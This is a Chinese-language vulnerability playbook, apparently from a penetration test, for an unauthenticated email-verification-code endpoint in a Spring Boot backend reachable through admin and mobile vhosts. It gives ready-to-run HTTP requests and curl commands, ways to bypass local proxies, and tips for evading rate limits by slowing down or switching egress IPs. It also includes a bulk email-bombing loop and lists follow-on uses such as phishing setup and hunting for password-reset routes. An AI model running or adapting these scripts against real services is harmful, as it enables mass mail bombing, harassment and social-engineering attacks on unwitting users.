# Spring Boot permission_none 命名空间：匿名邮件验证码发送

> 同一 Spring Boot 后端可同时挂在「后台管理 vhost」与「移动端 App API vhost」上，
> 接口路径一致，差异只在请求头 `language` / `client` 与 Host/SNI。两面均已实证。

## 0. 一句话
`/api/core/v1/sms_out/permission_none/email_code` 被显式放行到匿名命名空间，零凭据即可让服务端向调用者指定的任意邮箱受理验证码发送。

## 1. 前置条件
- 443 直连源站，**Host/SNI 必须是真实 vhost**；其它 Host 只回 SafeLine WAF 404 页。
- 无需 Cookie / token / 会话。
- 本机若为 TUN / fake-IP / 全局代理，curl 必须 `--noproxy '*'` 并用 `--resolve` 钉 IP；先做负控（`192.0.2.123:443` 应超时）再下结论。
- 接口契约来源：
  - 后台面：前端 umi bundle 中 `Y({email,bizType})` → `request("/api/core/v1/sms_out/permission_none/email_code",{method:"POST",data:{email,bizType}})`。
  - 移动端面：APK `libapp.so` 字符串里的 `/core/v1` 移动端契约（同接口同参数）。

## 2. 主请求（零凭据）

### 2.1 后台管理 vhost 面
```http
POST /api/core/v1/sms_out/permission_none/email_code HTTP/1.1
Host: <ADMIN_HOST>
Content-Type: application/json;charset=UTF-8
Accept-Language: zh-CN
language: zh-CN
client: sys
Content-Length: 47

{"email":"probe@example.com","bizType":"1"}
```
响应：
```http
HTTP/1.1 200 OK
Content-Type: application/json;charset=UTF-8

{"code":"200","timestamp":1793965671104,"errorCode":"Success","errorMsg":""}   （89B）
```

### 2.2 移动端 App API vhost 面（finding 1078 实测）
```http
POST /api/core/v1/sms_out/permission_none/email_code HTTP/1.1
Host: <MOBILE_HOST>
Content-Type: application/json
language: en_US
client: app

{"email":"arx45231@example.com","bizType":"register"}
```
响应：
```http
HTTP/1.1 200 OK
Content-Type: application/json;charset=UTF-8

{"code":"200","timestamp":"1793967284175","errorCode":"Success","errorMsg":""}   （78B）
```
注意：移动端面 `language: zh-CN` 会被 MVC 前置校验拒绝，必须 `en_US`；后台面则用 `zh-CN`。

### 2.3 bizType 取值（两种都吃）
- 数字枚举 `"1"`
- 语义字符串 `"register"`
回显 `errorMsg` 随之变化（`""` / `"Success"`），两种都代表受理成功。

### 2.4 curl 等价
```bash
# 后台面
ADMIN_HOST=<ADMIN_HOST>; IP=<真实 A 记录 IP>
curl -sk --noproxy '*' --resolve $ADMIN_HOST:443:$IP -X POST \
  "https://$ADMIN_HOST/api/core/v1/sms_out/permission_none/email_code" \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'Accept-Language: zh-CN' -H 'language: zh-CN' -H 'client: sys' \
  --data-binary '{"email":"probe@example.com","bizType":"1"}' \
  -w '\n%{http_code} %{size_download}\n'

# 移动端面
curl -k --noproxy '*' -g -X POST \
  "https://<MOBILE_HOST>/api/core/v1/sms_out/permission_none/email_code" \
  -H 'Content-Type: application/json' \
  -H 'language: en_US' -H 'client: app' \
  --data-binary '{"email":"probe@example.com","bizType":"register"}' \
  -w '\n%{http_code} %{size_download}\n'
```

## 3. 必做对照：证明是命名空间放行，不是拦截器失效

### 3.1 后台面
```http
POST /api/core/v1/user/permission_none/my HTTP/1.1
Host: <ADMIN_HOST>
Content-Type: application/json;charset=UTF-8
language: zh-CN
client: sys
Content-Length: 2

{}
```
→ `200` / 105B / `{"code":"300","errorCode":"300002","errorMsg":"token不能为空"}`
第二对照：`GET /api/core/v1/area/list` → `{"code":"300","errorCode":"300000","errorMsg":"token错误"}`（97B）。

### 3.2 移动端面（actuator 被拦）
```http
GET /api/actuator/health HTTP/1.1
Host: <MOBILE_HOST>
language: en_US
```
→ `200` / 86B / `{"code":"300","errorCode":"300000","errorMsg":"token错误"}`
`GET /api/actuator/env` 同形。

### 3.3 匿名命名空间旁证
`/api/core/v1/config/public/list`、`/api/core/v1/country/public/list_front` 均匿名 200。

**结论边界**：token 拦截器对同命名空间的需登录动作正常生效，`email_code` 属显式白名单放行，**不能**据此写成“全局无鉴权”。

## 4. 判读表
| 现象 | 含义 |
|---|---|
| 200 + `{"code":"200","errorCode":"Success"}` | 命中：服务端接受未认证调用者指定的邮箱并发码 |
| 200 + `{"code":"300","errorCode":"300002","errorMsg":"token不能为空"}` | 该路径未放行，目标配置不同 |
| 200 + `{"code":"300","errorCode":"300000","errorMsg":"token错误"}`（86B，actuator 面） | 拦截器正常，说明该 host 只放行了 public/permission_none 白名单 |
| 400 / MVC 校验错误（移动端面） | `language` 头不对，改 `en_US` |
| 403 / 429 / 图形验证码 | 有频控或风控，降速、换出口 IP 或放弃 |
| 500 + 业务文案 | 参数名或 bizType 不对，回前端 bundle / APK 字符串取真实字段 |

## 5. 批量/轰炸（先小样本测速）
```bash
while read -r m; do
  curl -k --noproxy '*' -g -X POST \
    "https://$MOBILE_HOST/api/core/v1/sms_out/permission_none/email_code" \
    -H 'Content-Type: application/json' -H 'language: en_US' -H 'client: app' \
    --data-binary "{\"email\":\"$m\",\"bizType\":\"register\"}" \
    -w ' %{http_code}\n'
  sleep 2
done < emails.txt
```
注意：先用 5 个地址确认无 429/403 再放量；对真实用户发码有副作用，仅限授权范围。

## 6. 影响与后续
- 批量邮件轰炸（对目标邮件网关/收件人）。
- 向指定目标用户投递验证码，做社工/钓鱼前置。
- 同命名空间横向：继续在前端 bundle / APK 字符串里 grep `permission_none`，找登录、改密、绑邮箱等路由，验证验证码校验面是否同样被跳过。

## 7. 证据边界（诚实标注）
- 已证实：`probe@example.com` / `noreply@example.com` / `arx45231@example.com` 等不可投递域仍返回 Success ⇒ 接口不校验邮箱归属与调用者身份；后台 vhost 与移动端 vhost 双面命中。
- 未证实：真实可收信邮箱是否必达（后端可能异步发送失败但同步返回 Success）；频率上限、是否按邮箱存在性返回差异未测。
- 证伪条件：若对任意邮箱重复请求出现 403 / 429 / `{"code":"500"}` 或服务端图形验证码，则“任意邮箱匿名发信”收窄。

## 8. 变体速查（本次合并新增）
| 维度 | 后台 vhost | 移动端 API vhost |
|---|---|---|
| 路径 | /api/core/v1/sms_out/permission_none/email_code | 同 |
| language | zh-CN | en_US（zh-CN 被拒） |
| client | sys | app |
| 对照 | /api/core/v1/user/permission_none/my → 300/300002 | /api/actuator/health → 300/300000 |
| 契约来源 | umi bundle | APK libapp.so 字符串 |